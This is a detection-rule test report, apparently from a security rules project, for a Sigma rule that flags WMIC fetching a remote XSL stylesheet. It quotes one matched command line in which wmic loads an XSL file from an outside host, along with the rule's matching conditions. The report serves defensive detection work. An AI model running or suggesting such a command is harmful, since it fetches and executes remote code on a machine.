# Rule 04 Test Report — WMIC Remote XSL Execution

- Rule file: `windows_sysmon_wmic_remote_xsl.yml`
- ATT&CK technique: T1047 — Windows Management Instrumentation
- Dataset: `exec_wmic_xsl_internet_sysmon_3_1_11.evtx`
- Log source: Sysmon Process Creation (Event ID 1)

## Test results

- YAML syntax validation: PASS
- Sample-logic test: PASS
- Total records inspected: 8
- Matching records: 1
- Matched image: `C:\Windows\System32\wbem\WMIC.exe`
- Matched command: `wmic process list /format:"https://a.uguu.se/x50IGVBRfr55_test.xsl"`

## Detection conditions

The rule matches when:
1. Image ends with `\wmic.exe`.
2. CommandLine contains `/format`, `http`, and `.xsl`.

## Assessment

The sample contains one event matching all configured conditions. Remote XSL execution is suspicious and warrants investigation. This sample alone does not establish successful compromise.

## Limitations

This is a test against a public training dataset, not a live production environment. The test validates the rule's matching logic against the sample; it is not a full Sigma backend execution test.

## Result

PASS — one matching event found.
